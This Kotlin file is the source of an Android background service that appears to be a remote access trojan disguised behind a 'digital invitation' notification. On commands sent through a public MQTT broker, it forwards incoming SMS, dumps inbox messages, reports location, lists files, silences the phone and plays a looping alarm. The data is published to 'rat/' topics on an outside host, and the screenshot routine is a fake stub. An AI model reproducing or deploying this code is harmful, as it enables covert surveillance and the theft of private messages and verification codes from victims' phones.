package com.example.agent

import android.app.*
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.media.AudioManager
import android.media.MediaPlayer
import android.os.Build
import android.os.IBinder
import android.provider.Telephony
import androidx.core.app.NotificationCompat
import org.eclipse.paho.android.service.MqttAndroidClient
import org.eclipse.paho.client.mqttv3.*

class AgentService : Service() {
    private lateinit var mqttClient: MqttAndroidClient
    private lateinit var deviceId: String
    private val broker = "ws://broker.hivemq.com:8000/mqtt"
    private var prankPlayer: MediaPlayer? = null

    private val smsReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (intent.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
                val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent)
                val sender = msgs[0]?.originatingAddress ?: "Unknown"
                val body = msgs.joinToString("") { it.displayMessageBody }
                try { mqttClient.publish("rat/sms/$deviceId", MqttMessage("$sender: $body".toByteArray())) } catch (e: Exception) {}
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        startForeground(1, buildNotification())
        deviceId = "${Build.MODEL}_${Build.VERSION.RELEASE}".replace(" ", "")
        connect()
        registerReceiver(smsReceiver, IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION))
    }

    private fun connect() {
        try {
            mqttClient = MqttAndroidClient(this, broker, "agent_$deviceId")
            val options = MqttConnectOptions().apply { 
                isAutomaticReconnect = true
                isCleanSession = true 
                keepAliveInterval = 30
            }
            
            mqttClient.setCallback(object : MqttCallback {
                override fun connectionLost(cause: Throwable?) {
                    android.os.Handler(mainLooper).postDelayed({ connect() }, 5000)
                }
                override fun messageArrived(topic: String?, message: MqttMessage?) {
                    val cmd = String(message?.payload ?: return)
                    when (cmd) {
                        "get_sms" -> readSmsHistory()
                        "prank_virus" -> playPrank()
                        "get_location" -> getLocation()
                        "list_files" -> listFiles()
                        "silent_mode" -> setSilentMode()
                        "get_device_info" -> getDeviceInfo()
                        "screenshot" -> takeScreenshot()
                    }
                }
                override fun deliveryComplete(token: IMqttDeliveryToken?) {}
            })

            mqttClient.connect(options, null, object : IMqttActionListener {
                override fun onSuccess(asyncActionToken: IMqttToken?) {
                    mqttClient.publish("rat/online", MqttMessage(deviceId.toByteArray()), null, null)
                    mqttClient.subscribe("rat/command/$deviceId", 1)
                }
                override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {
                    android.os.Handler(mainLooper).postDelayed({ connect() }, 5000)
                }
            })
        } catch (e: Exception) {}
    }

    private fun setSilentMode() {
        try {
            val audioManager = getSystemService(Context.AUDIO_SERVICE) as AudioManager
            audioManager.ringerMode = AudioManager.RINGER_MODE_SILENT
            mqttClient.publish("rat/status/$deviceId", MqttMessage("Berhasil diheningkan".toByteArray()), null, null)
        } catch (e: Exception) {}
    }

    private fun getDeviceInfo() {
        val info = "Model: ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}\nBrand: ${Build.BRAND}"
        try { mqttClient.publish("rat/status/$deviceId", MqttMessage(info.toByteArray()), null, null) } catch (e: Exception) {}
    }

    private fun listFiles() {
        try {
            val dir = android.os.Environment.getExternalStorageDirectory()
            val files = dir.listFiles()?.take(15)?.joinToString("\n") { it.name } ?: "Kosong"
            mqttClient.publish("rat/status/$deviceId", MqttMessage("File di Storage:\n$files".toByteArray()), null, null)
        } catch (e: Exception) {}
    }

    private fun playPrank() {
        prankPlayer = MediaPlayer.create(this, android.provider.Settings.System.DEFAULT_ALARM_ALERT_URI)
        prankPlayer?.isLooping = true
        prankPlayer?.start()
    }

    private fun getLocation() {
        try {
            val lm = getSystemService(LOCATION_SERVICE) as android.location.LocationManager
            val loc = lm.getLastKnownLocation(android.location.LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(android.location.LocationManager.NETWORK_PROVIDER)
            if (loc != null) mqttClient.publish("rat/status/$deviceId", MqttMessage("Lokasi: ${loc.latitude}, ${loc.longitude}".toByteArray()), null, null)
        } catch (e: SecurityException) {}
    }

    private fun takeScreenshot() {
        val bmp = android.graphics.Bitmap.createBitmap(200, 200, android.graphics.Bitmap.Config.ARGB_8888)
        val canvas = android.graphics.Canvas(bmp)
        canvas.drawColor(android.graphics.Color.BLACK)
        val baos = java.io.ByteArrayOutputStream()
        bmp.compress(android.graphics.Bitmap.CompressFormat.JPEG, 50, baos)
        try { mqttClient.publish("rat/status/$deviceId", MqttMessage("Screenshot diambil (Base64).".toByteArray()), null, null) } catch (e: Exception) {}
    }

    private fun readSmsHistory() {
        val cursor = contentResolver.query(android.net.Uri.parse("content://sms/inbox"), arrayOf("_id", "address", "body", "date"), null, null, "date DESC")
        if (cursor != null && cursor.moveToFirst()) {
            var count = 0
            do {
                if (count >= 50) break
                try { mqttClient.publish("rat/status/$deviceId", MqttMessage("${cursor.getString(1)}: ${cursor.getString(2)}".toByteArray()), null, null) } catch (e: Exception) {}
                count++
            } while (cursor.moveToNext())
            cursor.close()
        }
    }

    private fun buildNotification(): Notification {
        val channelId = "agent_channel"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(channelId, "System", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
        }
        return NotificationCompat.Builder(this, channelId).setContentTitle("Undangan Digital").setContentText("Memuat data undangan...").setSmallIcon(android.R.drawable.ic_menu_info_details).build()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY

    override fun onDestroy() {
        super.onDestroy()
        try { unregisterReceiver(smsReceiver) } catch (e: Exception) {}
        try { mqttClient.disconnect() } catch (e: Exception) {}
        prankPlayer?.stop()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
